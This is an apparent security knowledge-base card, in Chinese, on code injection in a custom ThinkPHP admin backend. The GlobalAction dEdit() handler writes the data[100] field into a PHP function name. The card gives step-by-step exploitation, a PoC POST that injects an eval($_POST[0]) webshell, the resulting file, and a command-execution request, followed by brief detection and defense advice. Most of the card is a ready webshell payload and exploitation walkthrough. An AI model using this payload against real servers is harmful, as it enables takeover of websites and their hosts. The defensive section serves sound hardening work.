---
id: web-php-rce-thinkphp-custom-backend-globalaction-dedit-file-write-code-injection
title: ThinkPHP 自定义后台 GlobalAction dEdit：data[100] 拼入 Action 函数名的代码注入 getshell
type: scenario
domain: web
path: web/php/rce
technique: thinkphp-custom-backend-globalaction-dedit-function-name-code-injection
tags:
- php
- thinkphp
- code-audit
- arbitrary-file-write
- code-injection
- webshell
- backend
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V957
  verified_at: '2026-11-18T06:25:33+08:00'
  notes: 已对照原文与22图核对：图19放大确认dEdit逻辑 if([100]&&[100]!=)（来自get_global_setting()['admin_url']）、unlink+fopen('wb')重写固定App/Lib/Action/Home/LvmqueAction.class.php、模板public function ".$url."(){require('App/Tpl/Admin/default/Index/login.html')}与卡片一致；图17 Seay报任意文件写入、图20 POST /Admin/global/dEdit 返回成功、图21命令执行whoami=SYSTEM、图22远程桌面均吻合；原文未给完整payload（卡片PoC为按注入点重构，已标注medium）
url: /docs/web/php/rce/web-php-rce-thinkphp-custom-backend-globalaction-dedit-file-write-code-injection/
draft: false
kb_aliases:
- GlobalAction dEdit 代码注入
- 后台全局设置写 shell
- LvmqueAction 函数名注入
- ThinkPHP 后台文件写入 getshell
- 网站设置参数代码注入
---

## 一句话结论

自定义后台的全局设置功能 `dEdit()` 把 `$_POST['data'][100]` 不加过滤地拼进生成 PHP 代码的函数名位置（`public function <$url>()`），并用 unlink + fopen('wb') 重写固定的 `App/Lib/Action/Home/LvmqueAction.class.php`；输入在函数名处闭合语法即可注入任意 PHP 代码（一句话），访问对应 Action 路由拿 WebShell——副作用是会破坏该后台路由文件导致后台无法访问，需再提交合法值恢复。

## 原理

- **功能背景**：站点允许管理员"变更后台访问路径"，实现方式是把后台路径写进 `Home/LvmqueAction.class.php`：先读全局设置里的 `admin_url`，若提交的 `data[100]` 非空且不同于当前值，就删除旧文件并按模板重写。
- **代码注入点**：模板为 `<?php class LvmqueAction extends HCommonAction { public function ".$url."(){ require('App/Tpl/Admin/default/Index/login.html'); } }`，`$url = $data[100]` 直接落在 `public function` 之后的函数名位置，既没有白名单也没有字符过滤。攻击者可用 `){...}public function x` 之类输入闭合原函数结构并插入任意方法体，生成的文件仍是合法 PHP 类。
- **为什么能写文件、但不是任意路径**：文件路径 `$path` 固定为 `App/Lib/Action/Home/LvmqueAction.class.php`，但 `unlink($path)` + `fopen($path,'wb')` + `fwrite` 全由用户请求触发，内容含用户可控代码，构成代码注入型文件写入；扫描器（如 Seay）对 `fopen($path,'w+')`/`fwrite($file,$str)`/`unlink($path)` 报"任意文件写入"即指此处。
- **写坏后台的原因**：该文件是后台路由 Action 的一部分，注入代码若语法不严谨或不再 require 登录模板，后台对应路由解析失败，表现为后台无法访问；文章第一次写入后后台即打不开，重新提交合法函数名恢复，再改用闭合正确的 payload 连上 shell。
- **定位方法**：后台"网站设置"能提交参数代码后，在源码中全局搜索功能地址 `/Admin/global/`，跟进到 `GlobalAction.class.php`，逐函数审计到 `dEdit()`。

## 触发条件

- 已获得后台管理员会话（本案先经伪静态路径注入 dump 管理员凭据登录后台）。
- 后台存在"全局设置/网站设置"一类功能，其保存接口对应 `dEdit()`，`data[100]`（后台路径字段）可控。
- 应用目录 `App/Lib/Action/Home/` 可写（PHP 进程权限足够），且文件可被 Web 访问解析。
- 提交值需与当前 `admin_url` 不同才会触发重写分支。

## 利用步骤

1. 登录后台，进入网站设置/全局设置功能点，确认存在可修改后台访问路径的参数（`data[100]`）。
2. 源码全局搜索 `/Admin/global/` 找到 `GlobalAction.class.php`，审计 `dEdit()` 确认 `$data[100]` 拼入函数名、unlink/fwrite 固定文件。
3. 构造 POST，在 `data[100]` 中闭合函数名并插入一句话方法，例如提交 `x(){eval($_POST[0]);}public function y`：
   - 生成代码变为 `public function x(){eval($_POST[0]);}public function y(){ require('...login.html'); }`，类结构仍合法。
4. 提交后原 `LvmqueAction.class.php` 被删除并重写；访问对应 Action 路由（如 `/Admin/global/x` 或按 Home 模块路由访问 `Lvmque/x`），POST `0=<命令>` 执行。
5. 若注入后后台登录页/路由无法访问（文件被写坏），重新提交一个合法函数名（或原 `admin_url`）重建文件恢复后台，再调整 payload 语法重试。
6. 拿到命令执行后按常规提权/远程桌面（本案中间件以高权限运行，直接管理员登录桌面）。

## PoC

```http
POST /Admin/global/dEdit HTTP/1.1
Host: target
Cookie: <管理员会话>
Content-Type: application/x-www-form-urlencoded

data[100]=x(){eval($_POST[0]);}public function y
```

生成文件（关键结构）：

```php
<?php class LvmqueAction extends HCommonAction {
    public function x(){eval($_POST[0]);}public function y(){
        require('App/Tpl/Admin/default/Index/login.html');
    }
}
```

```text
# 访问生成的 Action 并执行命令
POST /Admin/global/x  HTTP/1.1
...
0=whoami
```

## 变体与关联

- **同类写入形态**：后台"设置写配置/缓存/模板编辑/日志"等功能里"固定路径 + 模板拼接用户输入"的写入，都可用闭合语法的方式注入代码；任意路径可控时则演化为直接写 shell 文件。
- **关联**：本卡上游是后台凭据获取（同文伪静态路径注入卡）；库内 `web/php/rce` 下另有文件管理/编辑器/上传写壳类卡片，可对照"后台功能点写壳"的多种形态。
- **边界**：`data[100]` 等于当前 `admin_url` 时不进入写入分支；目录不可写或文件权限受限则失败；写坏 Action 文件会中断后台访问，操作前最好先备份或确认可恢复。

## 检测与防御

- **代码层**：禁止把任何请求参数拼进 PHP 代码字符串；后台路径字段只允许 `[a-zA-Z0-9_]` 并做长度校验；写文件改为写纯配置文件（JSON/INI）而非生成 PHP 类文件。
- **部署层**：Action/模板等代码目录对 Web 进程只读，写配置走独立可写目录；文件完整性监控（FIM）覆盖 `App/Lib/Action/` 下新增/变更。
- **行为检测**：后台保存接口的 POST 中出现 PHP 语法字符（`{`、`$`、`;`、`eval`、`require`）与异常长度；随后对同一 Action 路由的访问与命令参数。
- **应急**：发现后台设置字段被写入代码后，恢复备份的 Action 文件、审计同目录其他文件是否有异常改写、轮换后台凭据并检查中间件账号权限（本案为高权限系统用户，直接可登录桌面）。
